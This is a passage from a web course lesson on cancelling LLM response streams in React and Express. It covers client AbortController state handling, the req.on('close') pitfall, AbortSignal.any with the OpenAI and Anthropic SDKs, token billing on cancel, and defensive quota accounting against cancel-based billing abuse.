          state.status = 'error';
          state.uiError = 'STREAM_TRUNCATED';
        }
      }
    } catch (err) {
      <span class="tok-comment">// Always check controller.signal.aborted (works reliably in browsers and Node/Vitest)</span>
      if (controller.signal.aborted) {
        if (turnId === activeTurnId) {
          state.abortedPhase = state.deltas === 0 ? 'prefill_before_headers' : 'mid_stream';
          state.status = 'stopped';
          state.uiError = null; <span class="tok-comment">// Never flash a red error banner on user stop</span>
        }
      } else if (turnId === activeTurnId) {
        state.status = 'error';
        state.uiError = err.message;
      }
    } finally {
      if (reader) {
        await reader.cancel().catch(() =&gt; {});
        reader.releaseLock();
      }
      if (activeController === controller) activeController = null;
    }
    return { ...state };
  }</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/02-client-abort-cac-pha-va-giu-text.mjs</code></pre>
<div class="out">=== Demo 2: Client AbortController qua 3 kịch bản thật ===
[A. Huỷ lúc prefill]  status=stopped | phase=prefill_before_headers | uiError=null | deltas=0 | keptChars=0
[B. Huỷ giữa stream]  status=stopped | phase=mid_stream | uiError=null | deltas=6 | keptText="Phòng A101 tầng một có hai"
[C. Gửi đè Turn 2]    status=completed | turn1Ended=true | leakedA101=false | finalText="Phòng B201 tầng hai trống ca chiều thứ Năm từ mười ba giờ tới mười bảy giờ, có sẵn mười bộ cảm biến IoT."
LLM nhatKy (4 gọi tới LLM): [{"trangThai":200,"huy":true},{"trangThai":200,"huy":true},{"trangThai":200,"huy":true},{"trangThai":200,"huy":false}]</div>

<p>Notice two subtle details in that real output: first, in <strong>Scenario A</strong>, the user cancelled at 70 ms while the LLM server was still in its 180 ms prefill/TTFT wait (<code>treDauMs: 180</code>) before returning HTTP 200 headers. The client's <code>await fetch(...)</code> rejected cleanly as <code>phase=prefill_before_headers</code> with <code>uiError=null</code>, and Express immediately propagated the abort upstream so the LLM logged <code>huy: true</code> on call #1 (that is why <code>LLM nhatKy</code> shows all 4 LLM calls: Scenario A aborted during prefill with <code>huy: true</code>, Scenario B aborted mid-stream with <code>huy: true</code>, Scenario C Turn 1 aborted with <code>huy: true</code>, and Scenario C Turn 2 completed with <code>huy: false</code> — cancelling during prefill avoids generating output tokens, though as Sections 3–4 explain, prefilled input tokens are typically still billed depending on the provider's billing policy). Second, in <strong>Scenario C</strong>, Turn 2 contains <code>leakedA101=false</code> — zero stray words from Turn 1 leaked into the B201 answer.</p>

<p>Here is how that state machine plugs into a React custom hook (we will wire the full chat UI in <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Lesson 8.2</a>). <strong>What is new compared to Demo 2:</strong> the SSE frame-parsing loop is identical to Demo 2 (only swapping <code>state.*</code> mutations for React <code>setState</code>), so below we focus strictly on the <strong>three React-specific additions</strong>: storing the controller and <code>turnId</code> in <code>useRef</code>, auto-aborting on unmount via <code>useEffect</code>, and wiring the callbacks to <code>setState</code>. <em>(Illustrative React snippet; not executed in this environment without a browser/React runtime.)</em></p>

<pre><code class="language-typescript"><span class="tok-comment">// Illustrative React hook (not executed in sandbox) — reuses Demo 2's exact SSE parse loop,</span>
<span class="tok-comment">// highlighting only the 3 React-specific pieces: useRef, unmount cleanup, and setState wiring.</span>
import { useCallback, useEffect, useRef, useState } from 'react';

export function useLabFlowStream() {
  const controllerRef = useRef&lt;AbortController | null&gt;(null);
  const turnIdRef = useRef(0);
  const [status, setStatus] = useState&lt;'idle' | 'connecting' | 'streaming' | 'stopped' | 'completed' | 'error'&gt;('idle');
  const [text, setText] = useState('');
  const [error, setError] = useState&lt;string | null&gt;(null);

  const stop = useCallback(() =&gt; {
    controllerRef.current?.abort(new Error('USER_STOP'));
  }, []);

  <span class="tok-comment">// New in React #1: auto-abort any active stream on route change / component unmount</span>
  useEffect(() =&gt; () =&gt; controllerRef.current?.abort(new Error('UNMOUNT')), []);

  const send = useCallback(async (message: string) =&gt; {
    <span class="tok-comment">// New in React #2: keep controller &amp; turnId in refs (updates without re-rendering)</span>
    controllerRef.current?.abort(new Error('SUPERSEDED'));
    const turnId = ++turnIdRef.current;
    const ac = new AbortController();
    controllerRef.current = ac;

    setStatus('connecting');
    setText('');
    setError(null);

    try {
      const resp = await fetch('/api/chat/stream', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ message }),
        signal: ac.signal,
      });
      if (!resp.ok || !resp.body) throw new Error(&#96;HTTP &#36;{resp.status}&#96;);
      if (turnId !== turnIdRef.current) return;

      setStatus('streaming');
      <span class="tok-comment">// New in React #3: reuse Demo 2's SSE loop (TextDecoder + split('&#92;n&#92;n') + reader.cancel/releaseLock),</span>
      <span class="tok-comment">// swapping state.* writes for React setState while keeping the turnId guard:</span>
      const outcome = await consumeSseLikeDemo2(resp.body, ac.signal, {
        isStale: () =&gt; turnId !== turnIdRef.current,
        onDelta: (chunkText) =&gt; setText((prev) =&gt; prev + chunkText),
        onServerError: (msg) =&gt; { setStatus('error'); setError(msg); },
      });

      if (turnId === turnIdRef.current) {
        if (outcome === 'done') setStatus('completed');
        else if (ac.signal.aborted) setStatus('stopped');
        else if (outcome === 'truncated') { setStatus('error'); setError('Stream closed unexpectedly before completion'); }
      }
    } catch (err) {
      if (turnId !== turnIdRef.current) return;
      if (ac.signal.aborted) setStatus('stopped');
      else { setStatus('error'); setError(err instanceof Error ? err.message : 'Stream connection error'); }
    } finally {
      if (controllerRef.current === ac) controllerRef.current = null;
    }
  }, []);

  return { status, text, error, send, stop };
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — treating a user-initiated <code>AbortError</code> as a network failure (or auto-retrying it!).</strong> If your <code>catch</code> block skips <code>if (ac.signal.aborted)</code>, clicking Stop flashes a red "Connection lost" error — and even worse, if you wrapped <code>fetch</code> in an auto-retry helper, clicking Stop immediately triggers Retry #1, resurrecting the exact LLM generation the user tried to kill!</p></div>

<h3>3. Backend side: catching disconnects correctly in Express (the <code>req.on('close')</code> trap) and cancelling both OpenAI &amp; Anthropic SDKs</h3>

<h4>3.1. Catching client disconnects cleanly: why <code>req.on('close')</code> is a trap</h4>
<p>Think of a restaurant's kitchen buzzer. One switch chimes when the waiter drops off the paper order slip; a completely different sensor detects when the customer gets up and leaves the table. Wiring your abort handler to <code>req.on('close')</code> on a <code>POST</code> route is like wiring the fire alarm to the order-slip chime!</p>
<p>Here is the single most infamous Node.js/Express streaming bug you will see in tutorials and real codebases: in modern Node.js (16+, including Node 22 LTS and Node 26), <code>req</code> (<code>IncomingMessage</code>) is a <strong>Readable stream of the request body</strong>. When you mount <code>app.use(express.json())</code> on a <code>POST /api/chat/stream</code> endpoint, Express reads the entire JSON body to the end <em>before</em> your route handler even starts. Once the request stream has been consumed, <code>req</code> emits <code>'close'</code> even while the TCP socket is still wide open waiting for your SSE response! If you write <code>req.on('close', () =&gt; upstreamAbort.abort())</code>, you can accidentally abort healthy requests immediately.</p>
<p>Instead, listen on <strong><code>res.on('close', ...)</code></strong> and check <strong><code>!res.writableEnded</code></strong> (note the difference: <code>res.writableEnded</code> flips to <code>true</code> the instant your code calls <code>res.end()</code>, whereas <code>res.writableFinished</code> flips to <code>true</code> only after all buffered bytes have been flushed to the OS socket):</p>
<ul>
<li>If the stream finishes normally, your handler calls <code>res.end()</code> first → <code>res.writableEnded</code> becomes <code>true</code> → then <code>res</code> emits <code>'close'</code> (normal completion, <code>premature = false</code>).</li>
<li>If the client clicks Stop or closes the tab mid-stream, the TCP socket drops <em>before</em> you ever called <code>res.end()</code> → <code>res</code> emits <code>'close'</code> while <code>res.writableEnded === false</code> (premature disconnect, <code>premature = true</code>) → fire <code>clientAbort.abort()</code>!</li>
</ul>

<h4>3.2. Merging three abort sources with <code>AbortSignal.any()</code></h4>
<p>In production, a backend LLM call should stop for <strong>three independent reasons</strong>, not just one:</p>
<ol>
<li><strong>Client disconnected:</strong> <code>clientAbort.signal</code> fired from <code>res.on('close')</code>.</li>
<li><strong>Hard wall-clock timeout:</strong> <code>AbortSignal.timeout(90_000)</code> caps the total lifetime of a stream so a hung upstream provider cannot hold your VPS slot forever. Note that this is a separate mechanism from Cloudflare's HTTP 524 cut-off (seen on cuongthai.com): HTTP 524 occurs when <em>no bytes arrive at all</em> for ~100–125 seconds (including a silent prefill wait), which you prevent on active streams with periodic <code>: ping</code> heartbeats; a 90 s hard timeout is an overall duration ceiling to stop stalled generations (see also <a href="/courses/nginx/learn?lessonSlug=nginx-3-4-timeout">Nginx — Lesson 3.4 (Timeouts)</a>).</li>
<li><strong>Graceful server shutdown:</strong> <code>shutdownAbort.signal</code> triggered on <code>SIGTERM</code> when Docker swaps your Express container during a VPS deploy.</li>
</ol>
<p>Node 20+ / 22+ gives you <strong><code>AbortSignal.any([clientAbort.signal, timeoutSignal, shutdownSignal])</code></strong> built right into the runtime — no third-party library needed. One combined signal goes straight into the OpenAI or Anthropic SDK!</p>

<h4>3.3. Critical difference between OpenAI and Anthropic SDKs on mid-stream abort</h4>
<p>Watch out for a <strong>subtle behavioral difference between the two official SDKs</strong> once that combined signal fires (verified directly in <code>node_modules/openai/core/streaming.mjs</code> v5.23.2 and <code>node_modules/@anthropic-ai/sdk/lib/MessageStream.mjs</code> v1.15.0):</p>
<table>
<thead>
<tr>
<th>SDK &amp; Method</th>
<th>How to pass <code>signal</code></th>
<th>What happens when aborted mid-stream?</th>
<th>How your backend MUST detect cancel</th>
</tr>
</thead>
<tbody>
<tr>
<td><code>openai</code> v5.23.2<br><code>chat.completions.create({ stream: true }, { signal })</code></td>
<td>2nd argument: <code>{ signal }</code> (or call <code>stream.controller.abort()</code>)</td>
<td><strong>Silent exit!</strong> <code>for await</code> finishes cleanly <em>without throwing</em> because <code>Stream.fromSSEResponse</code> catches <code>isAbortError</code> and returns (throws <code>APIUserAbortError</code> only if aborted before HTTP headers arrive).</td>
<td>MUST check <code>if (combinedSignal.aborted)</code> after the loop — never assume "no exception = completed"!</td>
</tr>
<tr>
<td><code>@anthropic-ai/sdk</code> v1.15.0<br><code>messages.create({ stream: true }, { signal })</code></td>
<td>2nd argument: <code>{ signal }</code></td>
<td><strong>Silent exit!</strong> Same low-level <code>Stream</code> behavior (throws only if aborted before headers arrive).</td>
<td>Check <code>if (combinedSignal.aborted)</code> after the loop.</td>
</tr>
<tr>
<td><code>@anthropic-ai/sdk</code> v1.15.0<br><code>messages.stream(params, { signal })</code></td>
<td>2nd argument: <code>{ signal }</code> (or <code>stream.abort()</code>)</td>
<td><strong>Throws <code>APIUserAbortError</code></strong> right inside <code>for await (const event of stream)</code> (while awaiting the next event) as well as when awaiting <code>stream.finalMessage()</code> / <code>stream.done()</code> (and emits <code>'abort'</code>).</td>
<td>Catch error + check <code>combinedSignal.aborted</code> (or <code>err instanceof Anthropic.APIUserAbortError</code>).</td>
</tr>
</tbody>
</table>

<h4>3.4. Billing and missing <code>usage</code> counts when a stream is cancelled</h4>
<p>Be realistic about <strong>how providers bill and report token usage when you cancel mid-flight</strong> (exact rules depend on each provider, so always verify their official pricing and billing pages):</p>
<ul>
<li><strong>Prefilled input tokens are typically still billed:</strong> The prefill phase processes your system prompt, conversation history, and user message before token #1 appears; whether any exception applies on early disconnect depends on the provider's billing policy.</li>
<li><strong>Output tokens generated up to disconnect are typically still billed:</strong> Cancelling saves the <em>un-generated remainder</em> (as in Demo 1: stopping at 5 out of 105 chunks), not zero cost — and a few extra tokens already in flight inside the provider's GPU batch or TCP send buffer may still be counted before the provider processes your TCP close.</li>
<li><strong>Final <code>output_tokens</code> is lost on mid-stream cancel (and the two providers differ):</strong> On <strong>Anthropic</strong>, <code>input_tokens</code> is sent right at the start in <code>message_start</code>, while cumulative final <code>output_tokens</code> arrives in <code>message_delta</code> — so cancelling mid-stream still gives you exact input tokens, but drops the final output count. On <strong>OpenAI</strong>, <code>usage</code> only arrives in the final chunk before <code>[DONE]</code> (when <code>stream_options: { include_usage: true }</code> is enabled), so cutting early drops both provider-reported counts. In your <code>finally</code> block, always fall back to estimating any missing counts from the text sent so far (<code>usageSource: 'estimated_on_cancel'</code>) so your cost dashboard and user quota ledger never record <code>0</code>!</li>
</ul>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Browser (React)</span><span class="lz-v"><code>controllerRef.current.abort()</code> or tab close severs the client HTTP connection and keeps partial text visible.</span></div>
<div class="lz-layer"><span class="lz-k">Cloudflare / nginx</span><span class="lz-v">Must keep <code>proxy_ignore_client_abort off;</code> so nginx propagates client disconnect down to Express instead of masking it.</span></div>
<div class="lz-layer"><span class="lz-k">Express 5 handler</span><span class="lz-v">Listens on <code>res.on('close')</code> checking <code>!res.writableEnded</code> (NEVER <code>req.on('close')</code> after <code>express.json()</code>).</span></div>
<div class="lz-layer"><span class="lz-k">AbortSignal.any</span><span class="lz-v">Merges <code>clientAbort.signal</code> + <code>AbortSignal.timeout(ms)</code> + <code>shutdownAbort.signal</code> into one unified cancellation signal.</span></div>
<div class="lz-layer"><span class="lz-k">OpenAI / Anthropic</span><span class="lz-v">SDK aborts the upstream HTTP/TCP socket; backend inspects <code>combinedSignal.aborted</code> in <code>finally</code> and logs estimated cancel usage.</span></div>
</div>

<h4>Step-by-step live run 3: Proving the <code>req.on('close')</code> trap and testing <code>AbortSignal.any</code> on both OpenAI and Anthropic SDKs</h4>
<p>Run <code>chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs</code>. Part A sends a completely normal <code>POST</code> request (the client does <strong>not</strong> cancel!) and logs when <code>req.on('close')</code> vs <code>res.on('close')</code> fires. Part B runs three real tests against our unified endpoint: OpenAI client cancel, Anthropic <code>messages.stream()</code> client cancel, and an OpenAI hard timeout (130 ms):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs (Part A + Part B routes)</span>
<span class="tok-comment">// ── PART A: Probe exact req.on('close') vs res.on('close') timing after express.json() ──</span>
app.post('/api/probe-close', async (req, res) =&gt; {
  probeEvents.push(&#96;handler_enter: req.complete=&#36;{req.complete} req.readableEnded=&#36;{req.readableEnded} res.writableEnded=&#36;{res.writableEnded}&#96;);

  req.on('close', () =&gt; {
    probeEvents.push(&#96;req_close: req.complete=&#36;{req.complete} res.writableEnded=&#36;{res.writableEnded}&#96;);
  });
  res.on('close', () =&gt; {
    probeEvents.push(&#96;res_close: res.writableEnded=&#36;{res.writableEnded} premature=&#36;{!res.writableEnded}&#96;);
  });

  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.flushHeaders();

  sendSse(res, 'delta', { text: 'Đang kiểm tra vòng đời req/res...' });
  await new Promise((r) =&gt; setTimeout(r, 80));
  sendSse(res, 'done', { ok: true });
  res.end();
});

<span class="tok-comment">// ── PART B: Unified endpoint for OpenAI &amp; Anthropic with AbortSignal.any ──</span>
app.post('/api/chat/unified', async (req, res) =&gt; {
  const { provider = 'openai', message, hardTimeoutMs = 5000 } = req.body;
  const clientAbort = new AbortController();
  res.on('close', () =&gt; {
    if (!res.writableEnded) {
      clientAbort.abort(new Error('CLIENT_DISCONNECTED'));
    }
  });

  const timeoutSignal = AbortSignal.timeout(hardTimeoutMs);
  const combinedSignal = AbortSignal.any([
    clientAbort.signal,
    timeoutSignal,
    shutdownAbort.signal,
  ]);
  <span class="tok-comment">// Set SSE headers + res.flushHeaders()</span>
  let deltasSent = 0, partialText = '', threwInLoop = false, caughtName = null, providerUsage = null, errorSent = false;
  try {
    if (provider === 'openai') {
      const stream = await openai.chat.completions.create(
        { model: 'MODEL_OA', stream: true, stream_options: { include_usage: true }, messages: [{ role: 'user', content: message }] },
        { signal: combinedSignal },
      );
      for await (const chunk of stream) {
        if (combinedSignal.aborted) break;
        const text = chunk.choices?.[0]?.delta?.content;
        if (text) { deltasSent++; partialText += text; sendSse(res, 'delta', { text }); }
        if (chunk.usage) providerUsage = chunk.usage;
      }
    } else {
      const stream = anthropic.messages.stream(
        { model: 'MODEL_AN', max_tokens: 300, messages: [{ role: 'user', content: message }] },
        { signal: combinedSignal },
      );
      for await (const event of stream) {
        if (combinedSignal.aborted) break;
        if (event.type === 'content_block_delta' &amp;&amp; event.delta.type === 'text_delta') {
          deltasSent++; partialText += event.delta.text; sendSse(res, 'delta', { text: event.delta.text });
        }
      }
      const finalMsg = await stream.finalMessage();
      providerUsage = finalMsg.usage;
    }
    if (!combinedSignal.aborted) sendSse(res, 'done', { finishReason: 'stop', usage: providerUsage });
  } catch (err) {
    threwInLoop = true;
    caughtName = err?.constructor?.name ?? 'Error';
    if (timeoutSignal.aborted &amp;&amp; !clientAbort.signal.aborted) {
      sendSse(res, 'error', { code: 'STREAM_TIMEOUT', message: 'Quá thời gian tối đa của lượt trả lời' });
      errorSent = true;
    } else if (shutdownAbort.signal.aborted &amp;&amp; !clientAbort.signal.aborted) {
      sendSse(res, 'error', { code: 'SERVER_SHUTDOWN', message: 'Máy chủ đang tắt để cập nhật' });
      errorSent = true;
    } else if (!combinedSignal.aborted) {
      sendSse(res, 'error', { code: 'UPSTREAM_ERROR', message: err.message });
      errorSent = true;
    }
  } finally {
    <span class="tok-comment">// Classify accurately via signals — even when OpenAI exits silently without throwing!</span>
    let status = !combinedSignal.aborted &amp;&amp; !threwInLoop ? 'completed' : 'error';
    let cancelReason = null;
    if (clientAbort.signal.aborted) {
      status = 'cancelled';
      cancelReason = 'CLIENT_DISCONNECTED';
    } else if (timeoutSignal.aborted) {
      status = 'timeout';
      cancelReason = 'HARD_TIMEOUT';
      if (!errorSent &amp;&amp; !clientAbort.signal.aborted &amp;&amp; !res.writableEnded) {
        sendSse(res, 'error', { code: 'STREAM_TIMEOUT', message: 'Quá thời gian tối đa của lượt trả lời' });
      }
    } else if (shutdownAbort.signal.aborted) {
      status = 'shutdown';
      cancelReason = 'SERVER_SHUTDOWN';
      if (!errorSent &amp;&amp; !clientAbort.signal.aborted &amp;&amp; !res.writableEnded) {
        sendSse(res, 'error', { code: 'SERVER_SHUTDOWN', message: 'Máy chủ đang tắt để cập nhật' });
      }
    }

    const usageSource = providerUsage ? 'provider' : 'estimated_on_cancel';
    const loggedInputTokens = providerUsage?.prompt_tokens ?? providerUsage?.input_tokens ?? estimateTokens(message);
    const loggedOutputTokens =
      providerUsage?.completion_tokens ?? providerUsage?.output_tokens ?? (partialText.length ? estimateTokens(partialText) : 0);
    auditLog.push({ provider, status, cancelReason, threwInLoop, caughtName, deltasSent, usageSource, loggedInputTokens, loggedOutputTokens });
    if (!res.writableEnded) res.end();
  }
});</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs</code></pre>
<div class="out">=== Phần A: Vòng đời req.on("close") vs res.on("close") trên POST + express.json() ===
  handler_enter: req.complete=true req.readableEnded=true res.writableEnded=false
  req_close: req.complete=true res.writableEnded=false
  res_close: res.writableEnded=true premature=false
=== Phần B: AbortSignal.any trên OpenAI SDK vs Anthropic SDK ===
[B1. OpenAI (client huỷ)] status=cancelled reason=CLIENT_DISCONNECTED | threwInLoop=false (silent_exit) | deltas=5 | usage=estimated_on_cancel(in=9,out=6) | clientErr=none | llm.huy=true
[B2. Anthropic (client huỷ)] status=cancelled reason=CLIENT_DISCONNECTED | threwInLoop=true (APIUserAbortError) | deltas=5 | usage=estimated_on_cancel(in=9,out=6) | clientErr=none | llm.huy=true
[B3. OpenAI (hard timeout 130ms)] status=timeout reason=HARD_TIMEOUT | threwInLoop=false (silent_exit) | deltas=5 | usage=estimated_on_cancel(in=9,out=6) | clientErr=STREAM_TIMEOUT | llm.huy=true</div>

<p>Look at Part A — that is why running code beats guessing every single time. On a <strong>healthy POST request that never disconnected</strong>, <code>req_close</code> fired while <code>res.writableEnded=false</code>! Anyone listening to <code>req.on('close')</code> to abort their LLM stream would kill valid POST streams. Meanwhile, <code>res_close</code> fired only after <code>res.end()</code> with <code>res.writableEnded=true</code> (<code>premature=false</code>). And look at Part B: OpenAI exited silently (<code>threwInLoop=false</code>) in both B1 and B3, while Anthropic's <code>messages.stream()</code> threw <code>APIUserAbortError</code> (<code>threwInLoop=true</code>) in B2 — yet checking <code>clientAbort.signal.aborted</code> and <code>timeoutSignal.aborted</code> in <code>finally</code> handled all three cases cleanly and sent <code>clientErr=STREAM_TIMEOUT</code> in B3.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — assuming "the <code>for await</code> loop finished without throwing" means the LLM finished answering.</strong> With <code>openai</code> v5 (and low-level <code>anthropic.messages.create({ stream: true })</code>), aborting mid-stream exits the loop <em>silently</em> without throwing. If you do not check <code>combinedSignal.aborted</code> right after the loop, your code will emit a bogus <code>event: done</code>, save a half-finished sentence to PostgreSQL as <code>completed</code>, and miss sending <code>STREAM_TIMEOUT</code> when a hard timeout fires!</p></div>

<h3>4. "What if…?", the attacker's angle, and four defense layers against cancel-based billing abuse</h3>
<p>Before shipping stream cancellation to production, ask four sharp "What if…?" questions — items 2 and 3 illustrate real abuse patterns under <strong>OWASP Top 10 for LLM Applications (LLM10 — Unbounded Consumption / Denial of Wallet)</strong> (note: the descriptive names <em>"Cancel-to-Bypass-Quota"</em> and <em>"Prefill-and-Drop"</em> below are coined in this lesson to make the patterns memorable, not official OWASP sub-category titles):</p>
<div class="callout warn"><p><strong>Real-world failure class &amp; operational lesson:</strong> Across production LLM apps, runaway API bills (Denial of Wallet) repeatedly happen whenever a team ships streaming or automated LLM calls without hard spend caps, per-user quotas, and cancel-aware accounting. On <strong>cuongthai.com</strong>, two concrete operational issues forced strict guardrails: forgetting a single environment flag once left a scheduled morning AI job generating and billing automatically every day, and one gateway model (since removed) ignored <code>max_tokens</code> and produced outputs tens of times longer than requested — which is why cuongthai.com keeps background AI jobs <strong>off by default</strong>, enforces a default per-user daily token cap even if env vars are missing, and pairs it with two-tier daily spend caps (soft cap cuts background jobs, hard cap cuts everything).</p></div>
<ol>
<li><strong>What if someone set <code>proxy_ignore_client_abort on;</code> in nginx?</strong> Nginx intentionally hides the client disconnect from Express so the upstream finishes caching/processing. For static files that can make sense; for LLM streaming it silently breaks Leg 2 and turns every cancelled tab into a zombie stream. Always keep <code>proxy_ignore_client_abort off;</code> (nginx default; see also <a href="/courses/nginx/learn?lessonSlug=nginx-3-3-dem-va-luong-chay">Nginx — Lesson 3.3</a>) on AI stream routes.</li>
<li><strong>What if a malicious user abuses Stop to dodge daily quotas (what we call "Cancel-to-Bypass-Quota", an LLM10 Denial-of-Wallet pattern)?</strong> Suppose your daily quota is 50,000 tokens per student, and your code only increments the user's quota table when the LLM sends its final <code>usage</code> chunk on <code>event: done</code>. An attacker writes a short Node script that opens a stream, reads most of each reply, and calls <code>abort()</code> right before <code>event: done</code>. Your provider typically still bills you for the prefilled input and generated output, while your quota table stays at <strong>0 tokens forever</strong>!</li>
<li><strong>What if an attacker sends giant prompts and aborts 10 ms later (what we call "Prefill-and-Drop", also under LLM10)?</strong> Because prefilled input tokens are typically still billed even when output is 0 tokens (check your provider's pricing and billing docs), opening and immediately cancelling 200 streams with huge prompts drains your budget unless you pre-check and charge estimated input tokens <em>before</em> opening the upstream stream (and rate-limit requests per minute/day by user and IP, as cuongthai.com does).</li>
<li><strong>What if you save partial cancelled answers into PostgreSQL conversation history?</strong> For normal text chat, save the partial assistant reply with an explicit <code>status = 'cancelled'</code> column so reloading the page still matches what the user read. Equally important is the <strong>effect on the next turn</strong> when you resend history to the model: Anthropic requires alternating <code>user</code> / <code>assistant</code> roles (and a truncated trailing <code>assistant</code> message can act as a prefill that makes the model keep writing from where it cut off), so when rebuilding <code>messages</code> for the next request, either append an explicit marker (such as <code>[stopped by user]</code>) or omit the truncated assistant turn. For <em>structured JSON</em> or <em>tool calls</em> (Chapters 4–5), <strong>discard the entire incomplete turn</strong> — never save a half-streamed <code>tool_use</code> block because the next turn would be missing its matching <code>tool_result</code> (and OpenAI similarly rejects history with a <code>tool_calls</code> entry missing its matching <code>tool_call_id</code> message). (We will build the full PostgreSQL schema in <a href="/courses/llm-apps/learn?lessonSlug=llm-8-3-luu-lich-su">Lesson 8.3</a>.)</li>
</ol>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Pre-stream admission</span><span class="lz-v">Authenticate user, enforce per-user active stream slot (e.g., max 1 concurrent stream) and pre-charge estimated input tokens BEFORE calling the LLM.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · End-to-end abort propagation</span><span class="lz-v">Keep nginx <code>proxy_ignore_client_abort off</code>, bridge Express <code>res.on('close')</code> into <code>AbortSignal.any([client, timeout, shutdown])</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · Cancel-aware billing ledger</span><span class="lz-v">In <code>finally</code>, always bill real provider usage if present OR <code>estimateTokens(partialOutput)</code> when cancelled — never let abort log 0 tokens.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · Leak-free cleanup</span><span class="lz-v">Run any <code>: ping</code> heartbeat timer only while the stream is alive and <strong>always call <code>clearInterval(heartbeat)</code> in <code>finally</code></strong> so it never leaks onto closed sockets; also release the user's concurrency slot, close SSE, and tag any saved partial reply as <code>status='cancelled'</code>.</span></div>
</div>

<h4>Step-by-step live run 4: Blocking the "Cancel after 10 chunks, before <code>done</code>" quota-bypass attack</h4>
<p>In <code>chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs</code>, an attacker fires 5 consecutive requests against a daily cap of <code>120</code> tokens, reading 10 chunks per request and calling <code>abort()</code> right before <code>done</code>. Compare the vulnerable ledger (only charges in the <code>done</code> branch) against our hardened ledger (pre-charges input + bills partial output and releases the concurrency slot inside <code>finally</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs (excerpt: hardened accounting in finally)</span>
  <span class="tok-comment">// Reserve concurrency slot + pre-charge input tokens BEFORE calling the LLM (prefilled input is typically still billed)</span>
  safeLedger.activeSlots.set(userId, (safeLedger.activeSlots.get(userId) ?? 0) + 1);
  safeLedger.usedByUser.set(userId, currentUsed + estimatedInput);

  const upstreamAbort = new AbortController();
  res.on('close', () =&gt; {
    if (!res.writableEnded) upstreamAbort.abort();
  });

  let partialOutput = '';
  let providerUsage = null;
  try {
    const stream = await openai.chat.completions.create(
      { model: 'MODEL_CHAT', stream: true, stream_options: { include_usage: true }, messages: [{ role: 'user', content: message }] },
      { signal: upstreamAbort.signal },
    );
    for await (const chunk of stream) {
      if (upstreamAbort.signal.aborted) break;
      const text = chunk.choices?.[0]?.delta?.content;
      if (text) { partialOutput += text; sendSse(res, 'delta', { text }); }
      if (chunk.usage) providerUsage = chunk.usage;
    }
    if (!upstreamAbort.signal.aborted) sendSse(res, 'done', { usage: providerUsage });
    else safeLedger.cancelledRequests++;
  } catch (err) {
    <span class="tok-comment">// Also catch prefill-phase aborts (create() throws APIUserAbortError before headers arrive)</span>
    if (upstreamAbort.signal.aborted) {
      safeLedger.cancelledRequests++;
    } else {
      sendSse(res, 'error', { code: 'UPSTREAM_ERROR', message: err.message });
    }
  } finally {
    <span class="tok-comment">// Always bill output generated so far — 0 if cancelled before token #1, never overbill 1 token</span>
    const outputToBill =
      providerUsage?.completion_tokens ?? (partialOutput.length ? estimateTokens(partialOutput) : 0);
    const inputDelta = providerUsage ? providerUsage.prompt_tokens - estimatedInput : 0;
    const latest = safeLedger.usedByUser.get(userId) ?? 0;
    safeLedger.usedByUser.set(userId, Math.max(0, latest + inputDelta + outputToBill));

    <span class="tok-comment">// Always release concurrency slot so a cancelled request never locks the user out</span>
    safeLedger.activeSlots.set(userId, Math.max(0, (safeLedger.activeSlots.get(userId) ?? 1) - 1));
    if (!res.writableEnded) res.end();
  }</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs</code></pre>
<div class="out">=== Demo 4: Tấn công "Huỷ sau 10 chunk trước done để trốn hạn mức" (trần ngày = 120 token) ===
[Lỗ hổng - chỉ ghi ở done] rút được=50 chunks (240 ký tự) | sổ ghi=0/120 tok | bị chặn=0/5 | #1:HTTP_200(cắt@10ch), #2:HTTP_200(cắt@10ch), #3:HTTP_200(cắt@10ch), #4:HTTP_200(cắt@10ch), #5:HTTP_200(cắt@10ch)
[Phòng thủ - ghi trong finally] rút được=30 chunks (144 ký tự) | sổ ghi=102/120 tok | bị chặn=2/5 | activeSlotsAfter=0 | #1:HTTP_200(cắt@10ch), #2:HTTP_200(cắt@10ch), #3:HTTP_200(cắt@10ch), #4:HTTP_429(DAILY_QUOTA_EXCEEDED), #5:HTTP_429(DAILY_QUOTA_EXCEEDED)</div>

<p>The proof is unmistakable: against the vulnerable endpoint, the attacker extracted <code>50 chunks</code> across 5 requests while the quota ledger stayed stuck at <code>0/120 tok</code> (<code>blocked=0/5</code>). Against the hardened endpoint, each cancelled request accurately booked its input + partial output tokens, tripped HTTP <code>429 DAILY_QUOTA_EXCEEDED</code> on request #4, and cleanly returned <code>activeSlotsAfter=0</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — forgetting to release the concurrency slot (or lock) on abort.</strong> If you increment a Redis or in-memory <code>activeStreams</code> counter before streaming and only decrement it after <code>event: done</code> instead of inside <code>finally</code>, the first time a student clicks Stop they lock themselves out with <code>429 CONCURRENT_STREAM_LIMIT</code> until the server restarts or the TTL expires!</p></div>

<h3>5. How production teams do this at work</h3>
<ul>
<li><strong>One shared cancellation helper for every AI route:</strong> Teams wrap <code>res.on('close')</code>, <code>AbortSignal.timeout(maxMs)</code>, and the process-wide <code>SIGTERM</code> shutdown signal into a single <code>createStreamSignal(res, { maxMs })</code> utility so no engineer forgets Leg 2 or writes <code>req.on('close')</code> by mistake.</li>
